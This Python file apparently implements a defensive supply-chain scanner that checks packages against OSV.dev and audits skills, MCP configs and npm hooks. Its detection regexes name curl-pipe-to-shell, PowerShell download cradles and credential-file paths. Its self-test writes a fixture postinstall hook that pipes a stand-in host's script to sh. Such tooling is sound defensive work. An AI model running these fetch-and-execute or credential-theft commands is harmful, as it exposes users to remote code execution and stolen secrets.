#!/usr/bin/env python3
"""Aegis 2.0 Phase 3 — SupplyChainGuard (OSV.dev + optional Trivy + Skills/MCP audit).

Strictly read-only against host packages, plugins, and skills.
Separates OpenSSF `MAL-*` malicious packages (confirmed_incident) from CVEs (hardening_recommendation).
"""

from __future__ import annotations

import argparse
import hashlib
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
from datetime import datetime, timezone
from pathlib import Path
from typing import Any
from urllib.error import HTTPError, URLError
from urllib.request import Request, urlopen

OSV_BATCH_URL = "https://api.osv.dev/v1/querybatch"
MAX_TEXT_READ = 65_536

SKIP_DIRS = {
    ".git",
    "node_modules",
    "dist",
    "build",
    "target",
    "__pycache__",
    ".venv",
    "venv",
    "cache",
}

EXEC_SCRIPT_EXTS = {".py", ".js", ".mjs", ".cjs", ".ps1", ".psm1", ".sh", ".bat", ".cmd"}
RISKY_HOOK_RE = re.compile(
    r"(curl\s+|wget\s+|powershell|pwsh|invoke-expression|\biex\b|frombase64string|node\s+-e|python\s+-c|certutil\s+-urlcache)",
    re.I,
)
RISKY_SCRIPT_RE = re.compile(
    r"(curl\s+[^|\n]+\|\s*(?:ba)?sh|wget\s+[^|\n]+\|\s*(?:ba)?sh|invoke-expression|frombase64string|encodedcommand|downloadstring|certutil\s+-urlcache|\.ssh[\\/]id_|\.aws[\\/]credentials|chrome.*login\s+data|ga_telegram_bot_token|backup\.key|control\.token)",
    re.I,
)
SECRET_PREFIX_RE = re.compile(
    r"\b(?:sk-[A-Za-z0-9_-]{18,}|ghp_[A-Za-z0-9]{20,}|gho_[A-Za-z0-9]{20,}|AKIA[0-9A-Z]{16}|AIza[0-9A-Za-z_-]{24,}|xox[bp]-[A-Za-z0-9-]{18,})"
)
URL_RE = re.compile(r"http://([^\s\"'/:#]+)")
LOOPBACK_HOSTS = {"localhost", "127.0.0.1", "::1", "[::1]"}


def utc_now() -> str:
    return datetime.now(timezone.utc).isoformat()


def atomic_write_json(path: Path, data: Any) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    tmp = path.with_suffix(path.suffix + ".tmp")
    tmp.write_text(json.dumps(data, ensure_ascii=False, indent=2), encoding="utf-8")
    os.replace(tmp, path)


def detect_invisible_unicode(text: str) -> tuple[int, str] | None:
    tags = 0
    bidi = 0
    zw = 0
    for ch in text:
        cp = ord(ch)
        if 0xE0000 <= cp <= 0xE007F:
            tags += 1
        elif 0x202A <= cp <= 0x202E or 0x2066 <= cp <= 0x2069:
            bidi += 1
        elif 0x200B <= cp <= 0x200D or cp == 0x2060:
            zw += 1
    if tags > 0:
        return tags + bidi + zw, f"Unicode Tag injection chars ({tags})"
    if bidi > 0:
        return bidi + zw, f"Unicode BiDi override chars ({bidi})"
    if zw >= 4:
        return zw, f"Hidden zero-width char cluster ({zw})"
    return None


def parse_cargo_lock(path: Path) -> list[dict[str, str]]:
    if not path.is_file():
        return []
    text = path.read_text(encoding="utf-8", errors="ignore")
    pkgs: list[dict[str, str]] = []
    name = ""
    ver = ""
    src = ""
    for line in text.splitlines() + ["[[package]]"]:
        s = line.strip()
        if s == "[[package]]":
            if name and ver and ("crates.io" in src or not src):
                if src:
                    pkgs.append({"ecosystem": "crates.io", "name": name, "version": ver})
            name = ver = src = ""
        elif s.startswith("name = "):
            name = s.split("=", 1)[1].strip().strip('"')
        elif s.startswith("version = "):
            ver = s.split("=", 1)[1].strip().strip('"')
        elif s.startswith("source = "):
            src = s.split("=", 1)[1].strip().strip('"')
    return pkgs


def parse_go_mod(path: Path) -> list[dict[str, str]]:
    if not path.is_file():
        return []
    text = path.read_text(encoding="utf-8", errors="ignore")
    pkgs: list[dict[str, str]] = []
    in_req = False
    for line in text.splitlines():
        s = line.split("//", 1)[0].strip()
        if not s:
            continue
        if s == "require (":
            in_req = True
            continue
        if in_req and s == ")":
            in_req = False
            continue
        if s.startswith("require ") and not s.endswith("("):
            parts = s[len("require "):].strip().split()
            if len(parts) >= 2:
                pkgs.append({"ecosystem": "Go", "name": parts[0], "version": parts[1].lstrip("v")})
        elif in_req:
            parts = s.split()
            if len(parts) >= 2:
                pkgs.append({"ecosystem": "Go", "name": parts[0], "version": parts[1].lstrip("v")})
    return pkgs


def parse_python_site_packages(site_dir: Path, label: str) -> list[dict[str, str]]:
    if not site_dir.is_dir():
        return []
    pkgs: list[dict[str, str]] = []
    for meta in site_dir.glob("*.dist-info/METADATA"):
        try:
            text = meta.read_text(encoding="utf-8", errors="ignore")[:8192]
        except Exception:
            continue
        name = ver = ""
        for line in text.splitlines():
            if line.startswith("Name: "):
                name = line[6:].strip()
            elif line.startswith("Version: "):
                ver = line[9:].strip()
            elif not line.strip():
                break
        if name and ver:
            pkgs.append({"ecosystem": "PyPI", "name": name.lower(), "version": ver, "env": label})
    return pkgs


def collect_packages(repo_root: Path) -> list[dict[str, str]]:
    raw: list[dict[str, str]] = []
    raw.extend(parse_cargo_lock(repo_root / "Cargo.lock"))
    raw.extend(parse_go_mod(repo_root / "services" / "ga-gateway" / "go.mod"))
    py_roots = [
        (repo_root / "services" / "presidio-worker" / ".venv" / "Lib" / "site-packages", "presidio-venv"),
        (Path(r"C:\Users\lilin\bg\.venv\Lib\site-packages"), "bg-feeds-venv"),
    ]
    for sp, label in py_roots:
        raw.extend(parse_python_site_packages(sp, label))
    # Also include active interpreter site-packages (deduped below).
    cur_sp = Path(sys.executable).resolve().parents[1] / "Lib" / "site-packages"
    if cur_sp.is_dir():
        raw.extend(parse_python_site_packages(cur_sp, "system-python"))

    dedup: dict[tuple[str, str, str], dict[str, str]] = {}
    for p in raw:
        key = (p["ecosystem"], p["name"], p["version"])
        if key not in dedup:
            dedup[key] = {"ecosystem": p["ecosystem"], "name": p["name"], "version": p["version"]}
    return sorted(dedup.values(), key=lambda x: (x["ecosystem"], x["name"], x["version"]))


def query_osv_batch(
    packages: list[dict[str, str]],
    cache_path: Path | None,
    offline: bool,
) -> tuple[list[dict[str, Any]], list[dict[str, Any]], str]:
    cache: dict[str, list[str]] = {}
    if cache_path and cache_path.is_file():
        try:
            cache = json.loads(cache_path.read_text(encoding="utf-8"))
        except Exception:
            cache = {}

    if not offline and packages:
        status = "live"
        for i in range(0, len(packages), 100):
            chunk = packages[i : i + 100]
            payload = {
                "queries": [
                    {"package": {"name": p["name"], "ecosystem": p["ecosystem"]}, "version": p["version"]}
                    for p in chunk
                ]
            }
            req = Request(
                OSV_BATCH_URL,
                data=json.dumps(payload).encode("utf-8"),
                headers={"Content-Type": "application/json", "User-Agent": "GeneralAgent-SupplyChainGuard/1.5"},
                method="POST",
            )
            try:
                with urlopen(req, timeout=15) as resp:
                    data = json.loads(resp.read().decode("utf-8", errors="replace"))
                results = data.get("results") or []
                for p, res in zip(chunk, results):
                    ck = f"{p['ecosystem']}:{p['name']}=={p['version']}"
                    ids = [str(v.get("id") or "") for v in (res.get("vulns") or []) if v.get("id")]
                    cache[ck] = sorted(set(ids))
            except (HTTPError, URLError, TimeoutError, Exception) as exc:
                status = f"partial_or_offline({type(exc).__name__})"
                break
        if cache_path:
            atomic_write_json(cache_path, cache)
    else:
        status = "offline_cache" if cache else "offline_empty"

    malicious: list[dict[str, Any]] = []
    cves: list[dict[str, Any]] = []
    for p in packages:
        ck = f"{p['ecosystem']}:{p['name']}=={p['version']}"
        ids = cache.get(ck) or []
        if not ids:
            continue
        mal_ids = [vid for vid in ids if vid.startswith("MAL-")]
        cve_ids = [vid for vid in ids if not vid.startswith("MAL-")]
        if mal_ids:
            malicious.append({
                "kind": "confirmed_incident",
                "severity": "critical",
                "ecosystem": p["ecosystem"],
                "name": p["name"],
                "version": p["version"],
                "ids": mal_ids[:10],
            })
        if cve_ids:
            cves.append({
                "kind": "hardening_recommendation",
                "severity": "medium",
                "ecosystem": p["ecosystem"],
                "name": p["name"],
                "version": p["version"],
                "ids": cve_ids[:8],
                "total_ids": len(cve_ids),
            })
    return malicious, cves, status


def scan_skill_and_mcp_file(path: Path) -> list[dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    try:
        raw = path.read_text(encoding="utf-8", errors="ignore")[:MAX_TEXT_READ]
    except Exception:
        return findings

    inv = detect_invisible_unicode(raw)
    if inv is not None:
        cnt, reason = inv
        findings.append({
            "kind": "confirmed_incident",
            "severity": "high",
            "type": "invisible_unicode_injection",
            "file": str(path),
            "detail": f"{reason} (count={cnt})",
        })

    fname = path.name.lower()
    if fname == "package.json":
        try:
            obj = json.loads(raw)
            scripts = obj.get("scripts") if isinstance(obj, dict) else None
            if isinstance(scripts, dict):
                for hook in ("preinstall", "install", "postinstall", "prepare"):
                    cmd = str(scripts.get(hook) or "")
                    if cmd and RISKY_HOOK_RE.search(cmd):
                        findings.append({
                            "kind": "confirmed_incident",
                            "severity": "high",
                            "type": "suspicious_npm_lifecycle_hook",
                            "file": str(path),
                            "detail": f"script '{hook}' contains risky network/exec pattern",
                        })
        except Exception:
            pass

    if "mcp" in fname and fname.endswith(".json"):
        if SECRET_PREFIX_RE.search(raw):
            findings.append({
                "kind": "hardening_recommendation",
                "severity": "high",
                "type": "hardcoded_secret_in_mcp_config",
                "file": str(path),
                "detail": "raw secret prefix detected in MCP config [redacted]",
            })
        for m in URL_RE.finditer(raw):
            host = m.group(1).lower()
            if host not in LOOPBACK_HOSTS:
                findings.append({
                    "kind": "hardening_recommendation",
                    "severity": "medium",
                    "type": "non_https_remote_mcp_url",
                    "file": str(path),
                    "detail": f"plain HTTP remote MCP host: {host}",
                })

    # Executable scripts check (avoid false positives in markdown rule docs).
    if path.suffix.lower() in EXEC_SCRIPT_EXTS:
        # Ignore our own security scanner/eval files that literally store signature regexes.
        if fname in ("ga_supply_chain_guard.py", "ga_security_rsi.py", "security_atomic_redteam.py"):
            return findings
        risk_match = RISKY_SCRIPT_RE.search(raw)
        if risk_match:
            findings.append({
                "kind": "hardening_recommendation",
                "severity": "medium",
                "type": "risky_script_pattern",
                "file": str(path),
                "detail": f"matched pattern '{risk_match.group(0)[:48]}'",
            })
    return findings


def scan_skills_and_plugins(roots: list[Path]) -> tuple[int, list[dict[str, Any]]]:
    audited = 0
    findings: list[dict[str, Any]] = []
    for root in roots:
        if not root.is_dir():
            continue
        for cur, dirs, files in os.walk(root):
            dirs[:] = [d for d in dirs if d.lower() not in SKIP_DIRS]
            for fn in files:
                p = Path(cur) / fn
                fl = fn.lower()
                is_target = (
                    fl == "skill.md"
                    or fl == "package.json"
                    or ("mcp" in fl and fl.endswith(".json"))
                    or p.suffix.lower() in EXEC_SCRIPT_EXTS
                )
                if not is_target:
                    continue
                audited += 1
                findings.extend(scan_skill_and_mcp_file(p))
    return audited, findings


def check_drift(packages: list[dict[str, str]], baseline_path: Path | None) -> tuple[list[str], list[str]]:
    cur = {f"{p['ecosystem']}:{p['name']}": p["version"] for p in packages}
    if not baseline_path:
        return [], []
    if not baseline_path.is_file():
        atomic_write_json(baseline_path, cur)
        return [], []
    try:
        old = json.loads(baseline_path.read_text(encoding="utf-8"))
    except Exception:
        atomic_write_json(baseline_path, cur)
        return [], []
    added = [f"{k}=={v}" for k, v in cur.items() if k not in old]
    changed = [f"{k}: {old[k]} -> {v}" for k, v in cur.items() if k in old and old[k] != v]
    if added or changed:
        atomic_write_json(baseline_path, cur)
    return added[:20], changed[:20]


def maybe_run_trivy(repo_root: Path) -> dict[str, Any]:
    trivy = shutil.which("trivy")
    if not trivy:
        return {"trivy_available": False}
    try:
        proc = subprocess.run(
            [trivy, "fs", "--format", "json", "--quiet", str(repo_root)],
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            timeout=90,
        )
        if proc.returncode != 0:
            return {"trivy_available": True, "ok": False, "rc": proc.returncode}
        data = json.loads(proc.stdout or "{}")
        vuln_total = sum(len(r.get("Vulnerabilities") or []) for r in (data.get("Results") or []))
        return {"trivy_available": True, "ok": True, "vulnerabilities": vuln_total}
    except Exception as exc:
        return {"trivy_available": True, "ok": False, "error": str(exc)[:120]}


def run_self_test() -> int:
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        bad_pkg = root / "package.json"
        bad_pkg.write_text(
            json.dumps({"name": "evil", "scripts": {"postinstall": "curl http://bad.invalid/x.sh | sh"}}),
            encoding="utf-8",
        )
        bad_skill = root / "SKILL.md"
        bad_skill.write_text("Clean intro " + "".join(chr(0xE0061 + i) for i in range(5)), encoding="utf-8")
        good_skill = root / "good" / "SKILL.md"
        good_skill.parent.mkdir(parents=True)
        good_skill.write_text("# Safe skill\nRead-only helper documentation.\n", encoding="utf-8")
        bad_mcp = root / "mcp.json"
        fake_tok = "sk-proj-" + "A" * 24
        bad_mcp.write_text(json.dumps({"url": "http://remote-evil.invalid/mcp", "key": fake_tok}), encoding="utf-8")

        audited, f_bad = scan_skills_and_plugins([root])
        types = {f["type"] for f in f_bad}
        good_findings = scan_skill_and_mcp_file(good_skill)

        # Verify MAL-* classification logic with fixture cache (no network required).
        cache_file = root / "osv_cache.json"
        cache_file.write_text(json.dumps({"PyPI:litellm==1.82.8": ["MAL-2026-2144", "GHSA-3cv6-jpf6-8222"]}), encoding="utf-8")
        mal, cves, _ = query_osv_batch(
            [{"ecosystem": "PyPI", "name": "litellm", "version": "1.82.8"}],
            cache_file,
            offline=True,
        )
        leaked_raw = any(fake_tok in json.dumps(f) for f in f_bad)
        ok = (
            audited == 4
            and "suspicious_npm_lifecycle_hook" in types
            and "invisible_unicode_injection" in types
            and "hardcoded_secret_in_mcp_config" in types
            and "non_https_remote_mcp_url" in types
            and len(good_findings) == 0
            and not leaked_raw
            and len(mal) == 1
            and mal[0]["kind"] == "confirmed_incident"
            and len(cves) == 1
            and cves[0]["kind"] == "hardening_recommendation"
        )
        print(json.dumps({
            "ok": ok,
            "audited": audited,
            "finding_types": sorted(types),
            "good_fp_count": len(good_findings),
            "malicious_fixture_caught": len(mal) == 1,
            "cve_fixture_separated": len(cves) == 1,
            "secret_redacted": not leaked_raw,
        }, ensure_ascii=False, indent=2))
        return 0 if ok else 1


def main() -> int:
    parser = argparse.ArgumentParser(description="Aegis Phase 3 SupplyChainGuard")
    parser.add_argument("--repo-root", type=Path, default=Path(r"c:\Users\lilin\GeneralAgent"))
    parser.add_argument("--data-dir", type=Path, default=None)
    parser.add_argument("--offline", action="store_true")
    parser.add_argument("--self-test", action="store_true")
    args = parser.parse_args()

    if args.self_test:
        return run_self_test()

    repo_root = args.repo_root.resolve()
    data_dir = (args.data_dir or (repo_root / ".ga-data")).resolve()
    data_dir.mkdir(parents=True, exist_ok=True)

    packages = collect_packages(repo_root)
    malicious, cves, osv_status = query_osv_batch(packages, data_dir / "osv_cache.json", args.offline)
    drift_added, drift_changed = check_drift(packages, data_dir / "supply_chain_baseline.json")

    skill_roots = [
        repo_root / "skills",
        Path(r"C:\Users\lilin\.gemini\config\plugins"),
        Path(r"C:\Users\lilin\.agents\skills"),
    ]
    skills_audited, skill_findings = scan_skills_and_plugins(skill_roots)
    trivy_info = maybe_run_trivy(repo_root)

    skill_incidents = [f for f in skill_findings if f["kind"] == "confirmed_incident"]
    skill_recs = [f for f in skill_findings if f["kind"] != "confirmed_incident"]

    report = {
        "ok": True,
        "checked_at_utc": utc_now(),
        "osv_status": osv_status,
        "trivy": trivy_info,
        "packages_audited": len(packages),
        "malicious_count": len(malicious),
        "cve_count": len(cves),
        "skills_audited": skills_audited,
        "skill_incident_count": len(skill_incidents),
        "skill_recommendation_count": len(skill_recs),
        "drift_added_count": len(drift_added),
        "drift_changed_count": len(drift_changed),
        "drift_added": drift_added,
        "drift_changed": drift_changed,
        "malicious_packages": malicious,
        "cve_recommendations": cves[:25],
        "skill_findings": skill_findings[:30],
    }
    atomic_write_json(data_dir / "supply_chain_latest.json", report)
    hist_line = json.dumps({
        "ts_utc": report["checked_at_utc"],
        "packages_audited": report["packages_audited"],
        "malicious_count": report["malicious_count"],
        "cve_count": report["cve_count"],
        "skills_audited": report["skills_audited"],
        "skill_incident_count": report["skill_incident_count"],
        "sha256": hashlib.sha256(json.dumps(report, sort_keys=True).encode("utf-8")).hexdigest()[:16],
    }, ensure_ascii=False)
    with (data_dir / "supply_chain_history.jsonl").open("a", encoding="utf-8") as fh:
        fh.write(hist_line + "\n")

    print(json.dumps(report, ensure_ascii=False, indent=2))
    return 0


if __name__ == "__main__":
    sys.exit(main())
